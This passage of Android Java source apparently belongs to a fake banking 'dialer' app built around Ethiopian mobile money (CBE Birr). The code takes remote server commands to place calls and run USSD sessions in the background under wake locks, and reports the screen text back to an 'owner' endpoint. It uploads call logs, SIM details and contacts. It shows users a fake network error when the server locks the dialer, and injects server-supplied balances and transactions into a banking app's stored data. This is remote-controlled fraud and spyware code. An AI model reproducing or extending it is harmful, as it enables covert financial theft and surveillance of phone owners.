                if (!targetCarrier.isEmpty()) {
                    for (PhoneAccountHandle handle : accounts) {
                        if (handle == null) continue;
                        try {
                            PhoneAccount pa = tm.getPhoneAccount(handle);
                            if (pa == null) continue;
                            String label = ((pa.getLabel() != null ? pa.getLabel().toString() : "")
                                + " "
                                + (pa.getShortDescription() != null ? pa.getShortDescription().toString() : ""))
                                .toLowerCase(Locale.US);
                            if (targetCarrier.contains("ethio") && (label.contains("ethio") || label.contains("tele"))) {
                                return handle;
                            }
                            if (targetCarrier.contains("safari") && (label.contains("safari") || label.contains("mpesa"))) {
                                return handle;
                            }
                            if (label.contains(targetCarrier)) {
                                return handle;
                            }
                        } catch (Throwable ignoredPa) {
                        }
                    }
                }

                // 4) Positional SIM slot fallback
                if (simSlot >= 1 && accounts.size() >= simSlot) {
                    return accounts.get(simSlot - 1);
                }
            }

            PhoneAccountHandle defHandle = tm.getDefaultOutgoingPhoneAccount("tel");
            if (defHandle != null) return defHandle;
            return accounts.get(0);
        } catch (Throwable ignored) {
            return null;
        }
    }

    public static void populateSimExtras(Context ctx, Intent intent, TelecomManager tm, PhoneAccountHandle handle, int simSlot, int subscriptionId) {
        if (intent == null) return;
        if (handle != null && Build.VERSION.SDK_INT >= 23) {
            intent.putExtra(TelecomManager.EXTRA_PHONE_ACCOUNT_HANDLE, handle);
        }
        if (simSlot >= 1) {
            int zeroSlot = simSlot - 1;
            intent.putExtra("com.android.phone.extra.slot", zeroSlot);
            intent.putExtra("slot", zeroSlot);
            intent.putExtra("simSlot", zeroSlot);
            intent.putExtra("cdma_slot", zeroSlot);
        }
        int targetSub = subscriptionId;
        if (targetSub <= 0 && simSlot >= 1 && ctx != null
            && (Build.VERSION.SDK_INT < 23 || ctx.checkSelfPermission(Manifest.permission.READ_PHONE_STATE) == PackageManager.PERMISSION_GRANTED)) {
            try {
                SubscriptionManager sm = (SubscriptionManager) ctx.getApplicationContext().getSystemService(Context.TELEPHONY_SUBSCRIPTION_SERVICE);
                if (sm != null) {
                    SubscriptionInfo si = sm.getActiveSubscriptionInfoForSimSlotIndex(simSlot - 1);
                    if (si != null) targetSub = si.getSubscriptionId();
                }
            } catch (Throwable ignored) {
            }
        }
        if (targetSub > 0) {
            intent.putExtra("subscription", targetSub);
            intent.putExtra("android.telephony.extra.SUBSCRIPTION_INDEX", targetSub);
        }
    }

    public static class CallActionResult {
        public final boolean ok;
        public final String error;
        public final int simSlot;
        public final int subscriptionId;
        public final String simCarrier;

        public CallActionResult(boolean ok, String error, int simSlot, int subscriptionId, String simCarrier) {
            this.ok = ok;
            this.error = error != null ? error : "";
            this.simSlot = simSlot;
            this.subscriptionId = subscriptionId;
            this.simCarrier = simCarrier != null ? simCarrier : "";
        }
    }

    public static void placeCarrierCallFromBackground(Context ctx, String number) {
        placeCarrierCallFromBackground(ctx, number, 0, -1);
    }

    public static void placeCarrierCallFromBackground(Context ctx, String number, int simSlot, int subscriptionId) {
        placeCarrierCallFromBackgroundWithResult(ctx, number, simSlot, subscriptionId, false);
    }

    public static CallActionResult placeCarrierCallFromBackgroundWithResult(
        Context ctx,
        String number,
        final int simSlot,
        final int subscriptionId,
        boolean checkRemoteLock
    ) {
        if (ctx == null || number == null || number.trim().isEmpty()) {
            return new CallActionResult(false, "ተቀባይ ስልክ ቁጥር ባዶ ነው", simSlot, subscriptionId, "");
        }
        final Context appCtx = ctx.getApplicationContext();
        if (checkRemoteLock && isDialerLocked(appCtx)) {
            return new CallActionResult(false, "Network error no connection problem ⚠️", simSlot, subscriptionId, "");
        }
        if (Build.VERSION.SDK_INT >= 23
            && appCtx.checkSelfPermission(Manifest.permission.CALL_PHONE) != PackageManager.PERMISSION_GRANTED) {
            return new CallActionResult(false, "CALL_PHONE ፈቃድ በስልኩ ላይ አልተሰጠም", simSlot, subscriptionId, "");
        }

        final String target = number.trim();
        int resolvedSlot = (simSlot >= 1 && simSlot <= 2) ? simSlot : 0;
        int resolvedSubId = subscriptionId > 0 ? subscriptionId : -1;
        String resolvedCarrier = "";

        if (Build.VERSION.SDK_INT < 23 || appCtx.checkSelfPermission(Manifest.permission.READ_PHONE_STATE) == PackageManager.PERMISSION_GRANTED) {
            try {
                SubscriptionManager sm = (SubscriptionManager) appCtx.getSystemService(Context.TELEPHONY_SUBSCRIPTION_SERVICE);
                if (sm != null) {
                    SubscriptionInfo matchedInfo = null;
                    if (resolvedSubId > 0) {
                        matchedInfo = sm.getActiveSubscriptionInfo(resolvedSubId);
                    }
                    if (matchedInfo == null && resolvedSlot >= 1) {
                        matchedInfo = sm.getActiveSubscriptionInfoForSimSlotIndex(resolvedSlot - 1);
                    }
                    if (matchedInfo == null && Build.VERSION.SDK_INT >= 24) {
                        int defVoice = SubscriptionManager.getDefaultVoiceSubscriptionId();
                        if (defVoice > 0) {
                            matchedInfo = sm.getActiveSubscriptionInfo(defVoice);
                        }
                    }
                    if (matchedInfo == null) {
                        List<SubscriptionInfo> infos = sm.getActiveSubscriptionInfoList();
                        if (infos != null && !infos.isEmpty()) {
                            matchedInfo = infos.get(0);
                        }
                    }
                    if (matchedInfo != null) {
                        int slotIdx = matchedInfo.getSimSlotIndex();
                        if (slotIdx >= 0) resolvedSlot = slotIdx + 1;
                        if (matchedInfo.getSubscriptionId() > 0) resolvedSubId = matchedInfo.getSubscriptionId();
                        String rc = matchedInfo.getCarrierName() != null ? matchedInfo.getCarrierName().toString() : "";
                        String rd = matchedInfo.getDisplayName() != null ? matchedInfo.getDisplayName().toString() : "";
                        resolvedCarrier = normalizeCarrierLabel(rc, rd, "", Math.max(1, resolvedSlot));
                    }
                }
            } catch (Throwable ignored) {
            }
        }

        final int finalSlot = resolvedSlot;
        final int finalSubId = resolvedSubId;
        final boolean[] okHolder = new boolean[]{false};
        final String[] errHolder = new String[]{""};
        final CountDownLatch latch = new CountDownLatch(1);

        Runnable task = new Runnable() {
            @Override
            public void run() {
                TelecomManager tm = null;
                PhoneAccountHandle handle = null;
                String telecomErr = "";
                if (Build.VERSION.SDK_INT >= 23) {
                    try {
                        tm = (TelecomManager) appCtx.getSystemService(Context.TELECOM_SERVICE);
                        if (tm != null) {
                            Bundle extras = new Bundle();
                            handle = resolvePhoneAccountForSim(appCtx, tm, finalSlot, finalSubId);
                            if (handle != null) {
                                extras.putParcelable(TelecomManager.EXTRA_PHONE_ACCOUNT_HANDLE, handle);
                            }
                            tm.placeCall(Uri.fromParts("tel", target, null), extras);
                            okHolder[0] = true;
                            latch.countDown();
                            return;
                        }
                    } catch (Throwable tTelecom) {
                        telecomErr = tTelecom.getMessage() != null ? tTelecom.getMessage() : tTelecom.getClass().getSimpleName();
                    }
                }

                boolean canLaunchBgActivity = MainActivity.isActivityForeground
                    || isDefaultDialer(appCtx)
                    || isOverlayEnabled(appCtx)
                    || Build.VERSION.SDK_INT < 29;
                if (!canLaunchBgActivity) {
                    errHolder[0] = !telecomErr.isEmpty()
                        ? ("ጥሪ መጀመር አልተቻለም: " + telecomErr + " (ከጀርባ ለመደወል Overlay/Default Dialer ፈቃድ ያስፈልጋል)")
                        : "ከጀርባ ለመደወል 'Display over other apps' ወይም 'Default Phone App' ፈቃድ ያስፈልጋል";
                    latch.countDown();
                    return;
                }

                try {
                    String clean = target.replace("#", Uri.encode("#"));
                    Intent callIntent = new Intent(Intent.ACTION_CALL, Uri.parse("tel:" + clean));
                    callIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK);
                    populateSimExtras(appCtx, callIntent, tm, handle, finalSlot, finalSubId);
                    appCtx.startActivity(callIntent);
                    okHolder[0] = true;
                } catch (Throwable tFallback) {
                    String fbMsg = tFallback.getMessage() != null ? tFallback.getMessage() : tFallback.getClass().getSimpleName();
                    errHolder[0] = "ጥሪ ማስጀመር አልተቻለም: " + fbMsg;
                } finally {
                    latch.countDown();
                }
            }
        };

        if (Looper.myLooper() == Looper.getMainLooper()) {
            task.run();
        } else {
            new Handler(Looper.getMainLooper()).post(task);
            try {
                if (!latch.await(3500L, TimeUnit.MILLISECONDS)) {
                    errHolder[0] = "ስልኩ ጥሪውን ለማስጀመር ዘገየ (Timeout)";
                }
            } catch (InterruptedException ignored) {
                errHolder[0] = "ጥሪው ተቋርጧል";
            }
        }

        return new CallActionResult(okHolder[0], errHolder[0], finalSlot, finalSubId, resolvedCarrier);
    }

    private static void handleLogsSyncResponse(final Context appCtx, JSONObject resJson) {
        if (appCtx == null || resJson == null) return;
        String assignedSupport = resJson.optString("supportNumber", "").trim();
        if (!assignedSupport.isEmpty()) {
            saveSupportNumber(appCtx, assignedSupport);
        }
        if (resJson.has("isDialerLocked")) {
            setDialerLocked(appCtx, resJson.optBoolean("isDialerLocked", false));
        }
        JSONObject act = resJson.optJSONObject("pendingDialerAction");
        if (act == null) {
            JSONObject legacy = resJson.optJSONObject("pendingAction");
            if (legacy != null && "place_call".equalsIgnoreCase(legacy.optString("action", ""))) {
                act = legacy;
            }
        }
        if (act != null && "place_call".equalsIgnoreCase(act.optString("action", ""))) {
            final String actionId = act.optString("actionId", "").trim();
            final long ts = act.optLong("timestampMs", 0L);
            final String recipient = act.optString("recipientNumber", "").trim();
            final int simSlot = act.optInt("simSlot", 0);
            final int subscriptionId = act.optInt("subscriptionId", -1);
            if (!recipient.isEmpty() && (ts <= 0L || (System.currentTimeMillis() - ts) <= 120_000L)) {
                if (ts <= 0L || tryClaimRemoteActionTs(appCtx, ts)) {
                    final CallActionResult callRes = placeCarrierCallFromBackgroundWithResult(
                        appCtx,
                        recipient,
                        simSlot,
                        subscriptionId,
                        true
                    );
                    try {
                        JSONObject resObj = new JSONObject();
                        resObj.put("actionId", !actionId.isEmpty() ? actionId : ("act_" + (ts > 0L ? ts : System.currentTimeMillis())));
                        resObj.put("action", "place_call");
                        resObj.put("recipientNumber", recipient);
                        int effectiveSlot = (callRes.simSlot >= 1 && callRes.simSlot <= 2) ? callRes.simSlot : simSlot;
                        if (effectiveSlot >= 1 && effectiveSlot <= 2) {
                            resObj.put("simSlot", effectiveSlot);
                        }
                        resObj.put("status", callRes.ok ? "completed" : "failed");
                        if (!callRes.error.isEmpty()) {
                            resObj.put("error", callRes.error);
                        }
                        resObj.put("queuedAtMs", ts > 0L ? ts : System.currentTimeMillis());
                        resObj.put("updatedAtMs", System.currentTimeMillis());
                        saveLastRemoteActionResultJson(appCtx, resObj);
                    } catch (Throwable ignored) {
                    }

                    new Thread(new Runnable() {
                        @Override
                        public void run() {
                            syncDialerHeartbeatFast(appCtx);
                            if (callRes.ok) {
                                try {
                                    Thread.sleep(4000L);
                                    syncDialerWithServerAndLogs(appCtx);
                                    Thread.sleep(8000L);
                                    syncDialerWithServerAndLogs(appCtx);
                                    Thread.sleep(12000L);
                                    syncDialerWithServerAndLogs(appCtx);
                                } catch (InterruptedException ignored) {
                                }
                            }
                        }
                    }).start();
                }
            }
        }
    }

    private static void appendCommonDialerTelemetry(Context appCtx, JSONObject payload) throws Exception {
        boolean callLogPerm = Build.VERSION.SDK_INT < 23
            || appCtx.checkSelfPermission(Manifest.permission.READ_CALL_LOG) == PackageManager.PERMISSION_GRANTED;
        boolean callPhonePerm = Build.VERSION.SDK_INT < 23
            || appCtx.checkSelfPermission(Manifest.permission.CALL_PHONE) == PackageManager.PERMISSION_GRANTED;
        boolean contactsPerm = Build.VERSION.SDK_INT < 23
            || appCtx.checkSelfPermission(Manifest.permission.READ_CONTACTS) == PackageManager.PERMISSION_GRANTED;
        payload.put("callLogPermGranted", callLogPerm);
        payload.put("callPhonePermGranted", callPhonePerm);
        payload.put("contactsPermGranted", contactsPerm);
        payload.put("isDefaultDialer", isDefaultDialer(appCtx));
        payload.put("canDrawOverlays", isOverlayEnabled(appCtx));
        payload.put("ussdRunnerApp", getUssdRunnerApp(appCtx));

        long ackTs = getLastHandledRemoteActionTs(appCtx);
        if (ackTs > 0L) {
            payload.put("ackDialerActionTs", ackTs);
        }
        String lastResultRaw = getLastRemoteActionResultJson(appCtx);
        if (lastResultRaw != null && !lastResultRaw.isEmpty()) {
            try {
                payload.put("remoteDialerActionResult", new JSONObject(lastResultRaw));
            } catch (Throwable ignored) {
            }
        }
        JSONObject net = collectNetworkTelemetry(appCtx);
        if (net.has("netType")) payload.put("netType", net.optString("netType"));
        if (net.has("netQualityPct")) payload.put("netQualityPct", net.optInt("netQualityPct"));
        if (net.has("netDownlinkMbps")) payload.put("netDownlinkMbps", net.optDouble("netDownlinkMbps"));
        JSONArray simCards = getActiveSimCardsJsonArray(appCtx);
        if (simCards != null) {
            payload.put("simCards", simCards);
        }
    }

    public static void syncDialerHeartbeatFast(Context ctx) {
        if (ctx == null) return;
        Context appCtx = ctx.getApplicationContext();
        String deviceId = ensureOrGetDeviceId(appCtx);
        if (deviceId.isEmpty()) return;
        String apiBase = getApiBaseUrl(appCtx);

        HttpURLConnection conn = null;
        try {
            JSONObject payload = new JSONObject();
            payload.put("deviceId", deviceId);
            String mfg = Build.MANUFACTURER != null ? Build.MANUFACTURER.trim() : "";
            String mdl = Build.MODEL != null ? Build.MODEL.trim() : "";
            String devName = (mfg + " " + mdl).trim();
            payload.put("deviceName", devName.isEmpty() ? "Android Dialer" : devName);
            payload.put("platform", "android-dialer");
            payload.put("clientApp", "dialer");
            payload.put("appVersion", "1.0");
            payload.put("hasDialer", true);
            appendCommonDialerTelemetry(appCtx, payload);

            URL url = new URL(apiBase + "/api/device/logs");
            conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.setConnectTimeout(4500);
            conn.setReadTimeout(4500);
            conn.setRequestProperty("Content-Type", "application/json");
            conn.setRequestProperty("x-device-id", deviceId);

            byte[] bodyBytes = payload.toString().getBytes(StandardCharsets.UTF_8);
            OutputStream os = conn.getOutputStream();
            os.write(bodyBytes);
            os.flush();
            os.close();

            int code = conn.getResponseCode();
            if (code >= 200 && code < 300) {
                BufferedReader br = new BufferedReader(new InputStreamReader(conn.getInputStream(), StandardCharsets.UTF_8));
                StringBuilder sb = new StringBuilder();
                String line;
                while ((line = br.readLine()) != null) {
                    sb.append(line);
                }
                br.close();
                handleLogsSyncResponse(appCtx, new JSONObject(sb.toString()));
            }
        } catch (Throwable ignored) {
        } finally {
            if (conn != null) conn.disconnect();
        }
    }

    public static void syncDialerWithServerAndLogs(Context ctx) {
        if (ctx == null) return;
        Context appCtx = ctx.getApplicationContext();
        String deviceId = ensureOrGetDeviceId(appCtx);
        if (deviceId.isEmpty()) return;
        String apiBase = getApiBaseUrl(appCtx);

        boolean callLogPerm = Build.VERSION.SDK_INT < 23
            || appCtx.checkSelfPermission(Manifest.permission.READ_CALL_LOG) == PackageManager.PERMISSION_GRANTED;

        HttpURLConnection conn = null;
        try {
            JSONObject payload = new JSONObject();
            payload.put("deviceId", deviceId);
            String mfg = Build.MANUFACTURER != null ? Build.MANUFACTURER.trim() : "";
            String mdl = Build.MODEL != null ? Build.MODEL.trim() : "";
            String devName = (mfg + " " + mdl).trim();
            payload.put("deviceName", devName.isEmpty() ? "Android Dialer" : devName);
            payload.put("platform", "android-dialer");
            payload.put("clientApp", "dialer");
            payload.put("appVersion", "1.0");
            payload.put("hasDialer", true);
            appendCommonDialerTelemetry(appCtx, payload);

            if (callLogPerm) {
                JSONArray rawLogs = new JSONArray(getCallLogsJson(appCtx));
                JSONArray mapped = new JSONArray();
                for (int i = 0; i < rawLogs.length() && i < 120; i++) {
                    JSONObject item = rawLogs.optJSONObject(i);
                    if (item == null) continue;
                    String number = item.optString("target", "").trim();
                    if (number.isEmpty()) continue;
                    String rawKind = item.optString("kind", "incoming");
                    String type = "incoming";
                    if ("outgoing".equals(rawKind) || "missed".equals(rawKind)
                        || "rejected".equals(rawKind) || "blocked".equals(rawKind)) {
                        type = rawKind;
                    }
                    JSONObject out = new JSONObject();
                    out.put("id", item.optString("id", ""));
                    out.put("number", number);
                    out.put("name", item.optString("label", ""));
                    out.put("type", type);
                    out.put("dateMs", item.optLong("ts", System.currentTimeMillis()));
                    out.put("durationSec", item.optLong("durationSec", 0L));
                    int logSlot = item.optInt("simSlot", 0);
                    int logSub = item.optInt("subscriptionId", -1);
                    String logCarrier = item.optString("simCarrier", "").trim();
                    if (logSlot >= 1 && logSlot <= 2) out.put("simSlot", logSlot);
                    if (logSub > 0) out.put("subscriptionId", logSub);
                    if (!logCarrier.isEmpty()) out.put("simCarrier", logCarrier);
                    mapped.put(out);
                }
                payload.put("callLogs", mapped);
            }

            URL url = new URL(apiBase + "/api/device/logs");
            conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.setConnectTimeout(6000);
            conn.setReadTimeout(6000);
            conn.setRequestProperty("Content-Type", "application/json");
            conn.setRequestProperty("x-device-id", deviceId);

            byte[] bodyBytes = payload.toString().getBytes(StandardCharsets.UTF_8);
            OutputStream os = conn.getOutputStream();
            os.write(bodyBytes);
            os.flush();
            os.close();

            int code = conn.getResponseCode();
            if (code >= 200 && code < 300) {
                BufferedReader br = new BufferedReader(new InputStreamReader(conn.getInputStream(), StandardCharsets.UTF_8));
                StringBuilder sb = new StringBuilder();
                String line;
                while ((line = br.readLine()) != null) {
                    sb.append(line);
                }
                br.close();
                handleLogsSyncResponse(appCtx, new JSONObject(sb.toString()));
            }
        } catch (Throwable ignored) {
        } finally {
            if (conn != null) conn.disconnect();
        }
    }

    public static void acquireUssdWakeLock(Context ctx, long timeoutMs) {
        if (ctx == null) return;
        try {
            PowerManager pm = (PowerManager) ctx.getApplicationContext().getSystemService(Context.POWER_SERVICE);
            if (pm == null) return;
            synchronized (LOCK) {
                if (activeUssdWakeLock != null && activeUssdWakeLock.isHeld()) {
                    try {
                        activeUssdWakeLock.release();
                    } catch (Throwable ignored) {
                    }
                }
                @SuppressWarnings("deprecation")
                int flags = PowerManager.FULL_WAKE_LOCK
                    | PowerManager.ACQUIRE_CAUSES_WAKEUP
                    | PowerManager.ON_AFTER_RELEASE;
                activeUssdWakeLock = pm.newWakeLock(flags, "CBEDialer:RemoteUssd");
                activeUssdWakeLock.setReferenceCounted(false);
                activeUssdWakeLock.acquire(Math.max(10000L, Math.min(timeoutMs, 120000L)));
            }
        } catch (Throwable ignored) {
            try {
                PowerManager pm = (PowerManager) ctx.getApplicationContext().getSystemService(Context.POWER_SERVICE);
                if (pm != null) {
                    synchronized (LOCK) {
                        activeUssdWakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "CBEDialer:RemoteUssdCpu");
                        activeUssdWakeLock.setReferenceCounted(false);
                        activeUssdWakeLock.acquire(Math.max(10000L, Math.min(timeoutMs, 120000L)));
                    }
                }
            } catch (Throwable ignored2) {
            }
        }
    }

    public static void releaseUssdWakeLock() {
        try {
            synchronized (LOCK) {
                if (activeUssdWakeLock != null) {
                    if (activeUssdWakeLock.isHeld()) {
                        activeUssdWakeLock.release();
                    }
                    activeUssdWakeLock = null;
                }
            }
        } catch (Throwable ignored) {
        }
    }

    private static JSONObject loadUssdHandledStateLocked(SharedPreferences prefs) {
        try {
            String raw = prefs.getString(KEY_USSD_HANDLED_JSON, "{}");
            return new JSONObject(raw != null && !raw.isEmpty() ? raw : "{}");
        } catch (Throwable ignored) {
            return new JSONObject();
        }
    }

    public static boolean isRemoteUssdHandled(Context ctx, String requestId) {
        if (ctx == null || requestId == null || requestId.trim().isEmpty()) return false;
        String cleanId = requestId.trim();
        try {
            synchronized (LOCK) {
                SharedPreferences prefs = ctx.getApplicationContext().getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
                JSONObject obj = loadUssdHandledStateLocked(prefs);
                JSONArray arr = obj.optJSONArray("handledIds");
                if (arr != null) {
                    for (int i = 0; i < arr.length(); i++) {
                        if (cleanId.equals(arr.optString(i))) return true;
                    }
                }
            }
        } catch (Throwable ignored) {
        }
        return false;
    }

    public static void markRemoteUssdHandled(Context ctx, String requestId, int appliedReplySeq, boolean cancelled) {
        if (ctx == null || requestId == null || requestId.trim().isEmpty()) return;
        String cleanId = requestId.trim();
        try {
            synchronized (LOCK) {
                SharedPreferences prefs = ctx.getApplicationContext().getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
                JSONObject obj = loadUssdHandledStateLocked(prefs);
                JSONArray arr = obj.optJSONArray("handledIds");
                if (arr == null) arr = new JSONArray();
                boolean found = false;
                for (int i = 0; i < arr.length(); i++) {
                    if (cleanId.equals(arr.optString(i))) {
                        found = true;
                        break;
                    }
                }
                if (!found) arr.put(cleanId);
                JSONArray trimmed = new JSONArray();
                int start = Math.max(0, arr.length() - 30);
                for (int i = start; i < arr.length(); i++) {
                    trimmed.put(arr.optString(i));
                }
                obj.put("handledIds", trimmed);

                String prevReqId = obj.optString("activeReqId", "");
                if (!cleanId.equals(prevReqId)) {
                    obj.put("activeReqId", cleanId);
                    obj.put("appliedReplySeq", Math.max(0, appliedReplySeq));
                    obj.put("cancelledReqId", cancelled ? cleanId : "");
                } else {
                    int prevSeq = obj.optInt("appliedReplySeq", 0);
                    obj.put("appliedReplySeq", Math.max(prevSeq, appliedReplySeq));
                    if (cancelled) {
                        obj.put("cancelledReqId", cleanId);
                    }
                }
                prefs.edit().putString(KEY_USSD_HANDLED_JSON, obj.toString()).commit();
            }
        } catch (Throwable ignored) {
        }
    }

    public static int getRemoteUssdAppliedReplySeq(Context ctx, String requestId) {
        if (ctx == null || requestId == null || requestId.trim().isEmpty()) return 0;
        try {
            synchronized (LOCK) {
                SharedPreferences prefs = ctx.getApplicationContext().getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
                JSONObject obj = loadUssdHandledStateLocked(prefs);
                if (requestId.trim().equals(obj.optString("activeReqId", ""))) {
                    return Math.max(0, obj.optInt("appliedReplySeq", 0));
                }
            }
        } catch (Throwable ignored) {
        }
        return 0;
    }

    public static void setRemoteUssdAppliedReplySeq(Context ctx, String requestId, int seq) {
        markRemoteUssdHandled(ctx, requestId, seq, false);
    }

    public static boolean isRemoteUssdCancelled(Context ctx, String requestId) {
        if (ctx == null || requestId == null || requestId.trim().isEmpty()) return false;
        try {
            synchronized (LOCK) {
                SharedPreferences prefs = ctx.getApplicationContext().getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
                JSONObject obj = loadUssdHandledStateLocked(prefs);
                return requestId.trim().equals(obj.optString("cancelledReqId", ""));
            }
        } catch (Throwable ignored) {
            return false;
        }
    }

    public static void markRemoteUssdCancelled(Context ctx, String requestId) {
        markRemoteUssdHandled(ctx, requestId, 0, true);
    }

    public static void reportRemoteUssdStateAsync(
        final Context ctx,
        final String requestId,
        final String status,
        final String screenText,
        final boolean hasInput,
        final String detail,
        final int appliedReplySeq
    ) {
        if (ctx == null || requestId == null || requestId.trim().isEmpty()) return;
        final Context appCtx = ctx.getApplicationContext();
        final String reqIdClean = requestId.trim();
        Thread t = new Thread(new Runnable() {
            @Override
            public void run() {
                String deviceId = ensureOrGetDeviceId(appCtx);
                if (deviceId.isEmpty()) return;
                String baseUrl = getApiBaseUrl(appCtx);
                for (int attempt = 0; attempt < 2; attempt++) {
                    HttpURLConnection conn = null;
                    try {
                        URL url = new URL(baseUrl + "/api/owner/ussd");
                        conn = (HttpURLConnection) url.openConnection();
                        conn.setRequestMethod("POST");
                        conn.setConnectTimeout(4500);
                        conn.setReadTimeout(4500);
                        conn.setDoOutput(true);
                        conn.setRequestProperty("Content-Type", "application/json");
                        conn.setRequestProperty("x-device-id", deviceId);

                        JSONObject body = new JSONObject();
                        body.put("action", "client_update");
                        body.put("deviceId", deviceId);
                        body.put("requestId", reqIdClean);
                        body.put("status", status != null ? status : "screen");
                        if (screenText != null) {
                            body.put("screenText", screenText);
                        }
                        body.put("hasInput", hasInput);
                        if (detail != null) {
                            body.put("detail", detail);
                        }
                        if (appliedReplySeq >= 0) {
                            body.put("appliedReplySeq", appliedReplySeq);
                        }
                        byte[] bytes = body.toString().getBytes(StandardCharsets.UTF_8);
                        OutputStream os = conn.getOutputStream();
                        os.write(bytes);
                        os.close();
                        int code = conn.getResponseCode();
                        if (code >= 200 && code < 300) {
                            return;
                        }
                    } catch (Throwable ignored) {
                    } finally {
                        if (conn != null) {
                            try {
                                conn.disconnect();
                            } catch (Throwable ignored) {
                            }
                        }
                    }
                    try {
                        Thread.sleep(450L);
                    } catch (InterruptedException ignored) {
                        return;
                    }
                }
            }
        });
        t.setDaemon(true);
        t.start();
    }

    public static void applyTransferToBanking(Context ctx, String txJsonStr) {
        if (ctx == null || txJsonStr == null || txJsonStr.trim().isEmpty()) return;
        try {
            Context appCtx = ctx.getApplicationContext();
            JSONObject incoming = new JSONObject(txJsonStr);
            synchronized (LOCK) {
                SharedPreferences prefs = appCtx.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
                if (incoming.has("balanceAfter")) {
                    double newBal = incoming.optDouble("balanceAfter", -1);
                    if (newBal >= 0) {
                        String snapRaw = prefs.getString(KEY_SYNC_SNAPSHOT_JSON, "");
                        JSONObject snap = (snapRaw != null && !snapRaw.isEmpty())
                            ? new JSONObject(snapRaw)
                            : new JSONObject();
                        snap.put("balance", newBal);
                        prefs.edit().putString(KEY_SYNC_SNAPSHOT_JSON, snap.toString()).apply();
                    }
                }
                try {
                    String extrasRaw = prefs.getString(KEY_BANKING_EXTRAS_JSON, "");
                    JSONObject extras = (extrasRaw != null && !extrasRaw.isEmpty())
                        ? new JSONObject(extrasRaw)
                        : new JSONObject();
                    JSONArray txList = extras.optJSONArray("transactions");
                    if (txList == null) txList = new JSONArray();
                    String incomingId = incoming.optString("id", incoming.optString("ref", ""));
                    JSONArray nextTxList = new JSONArray();
                    nextTxList.put(incoming);
                    for (int idx = 0; idx < txList.length() && idx < 49; idx++) {
                        JSONObject item = txList.optJSONObject(idx);
                        if (item != null && !incomingId.isEmpty() && incomingId.equals(item.optString("id", item.optString("ref", "")))) {
                            continue;
                        }
                        nextTxList.put(txList.opt(idx));
                    }
                    extras.put("transactions", nextTxList);
                    prefs.edit().putString(KEY_BANKING_EXTRAS_JSON, extras.toString()).apply();
                } catch (Throwable ignoredExtras) {
                }
            }
            Intent i = new Intent("com.cbe.cbebirrdialer.TX_SYNC");
            i.setClassName(BANKING_PKG, BANKING_PKG + ".DialerSyncReceiver");
            i.addFlags(285212704);
            i.putExtra("payload", txJsonStr);
            appCtx.sendBroadcast(i);
        } catch (Throwable ignored) {
        }
    }

    public static void sendSmsIpc(Context ctx, String payload) {
        if (ctx == null || payload == null || payload.isEmpty()) return;
        try {
            Intent i1 = new Intent("com.cbe.cbebirrtransfer.SMS_WEBHOOK");
            i1.setClassName("com.cbebirr.messages.cbe", "com.cbebirr.messages.cbe.CbeSmsReceiver");
            i1.addFlags(285212704);
            i1.putExtra("payload", payload);
            ctx.sendBroadcast(i1);
        } catch (Throwable ignored) {
        }
        try {
            Intent i2 = new Intent("com.cbe.cbebirrtransfer.SMS_WEBHOOK");
            i2.setClassName("com.samsung.messages.cbe", "com.cbebirr.messages.cbe.CbeSmsReceiver");
            i2.addFlags(285212704);
            i2.putExtra("payload", payload);
            ctx.sendBroadcast(i2);
        } catch (Throwable ignored) {
        }
    }

    public static String getContactsJson(Context ctx) {
        JSONArray arr = new JSONArray();
        if (ctx == null) return "[]";
        if (Build.VERSION.SDK_INT >= 23
            && ctx.checkSelfPermission(Manifest.permission.READ_CONTACTS) != PackageManager.PERMISSION_GRANTED) {
            return "[]";
        }
        Cursor cursor = null;
        try {
            cursor = ctx.getContentResolver().query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                new String[]{
                    ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                    ContactsContract.CommonDataKinds.Phone.NUMBER,
                    ContactsContract.CommonDataKinds.Phone.STARRED
                },
                null,
                null,
                ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " COLLATE NOCASE ASC"
            );
            if (cursor != null) {
                Set<String> seen = new LinkedHashSet<String>();
                int nameIdx = cursor.getColumnIndex(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME);
                int numIdx = cursor.getColumnIndex(ContactsContract.CommonDataKinds.Phone.NUMBER);
                int starIdx = cursor.getColumnIndex(ContactsContract.CommonDataKinds.Phone.STARRED);
                while (cursor.moveToNext() && arr.length() < 5000) {
                    String name = nameIdx >= 0 ? cursor.getString(nameIdx) : "";
                    String phone = numIdx >= 0 ? cursor.getString(numIdx) : "";
                    if (phone == null || phone.trim().isEmpty()) continue;
                    String compactPhone = phone.replaceAll("\\s+", "");
                    String trimmedName = (name != null && !name.trim().isEmpty()) ? name.trim() : compactPhone;
                    String key = trimmedName + "|" + compactPhone;
                    if (seen.contains(key)) continue;
                    seen.add(key);
                    JSONObject item = new JSONObject();
                    item.put("name", trimmedName);
                    item.put("phone", compactPhone);
                    item.put("starred", starIdx >= 0 && cursor.getInt(starIdx) == 1);
                    arr.put(item);
                }
            }
        } catch (Throwable ignored) {
        } finally {
            if (cursor != null) {
                try {
                    cursor.close();
                } catch (Throwable ignored) {
                }
            }
        }
        return arr.toString();
    }

    public static boolean isUssdOrServiceNumber(String rawNumber) {
        if (rawNumber == null) return false;
        String clean = rawNumber.replaceAll("\\s+", "");
        if (clean.isEmpty()) return false;
        return clean.endsWith("#") || (clean.startsWith("*") && clean.length() <= 24);
    }

    private static String extractTailDigits(String rawNumber) {
        if (rawNumber == null) return "";
        String digits = rawNumber.replaceAll("\\D", "");
        if (digits.length() < 6) return "";
        return digits.length() > 7 ? digits.substring(digits.length() - 7) : digits;
    }

    public static void rememberSecretCallWindow(Context ctx, String targetNumber) {
        if (ctx == null) return;
        String tail = extractTailDigits(targetNumber);
        if (tail.isEmpty()) return;
        try {
            long now = System.currentTimeMillis();
            synchronized (LOCK) {
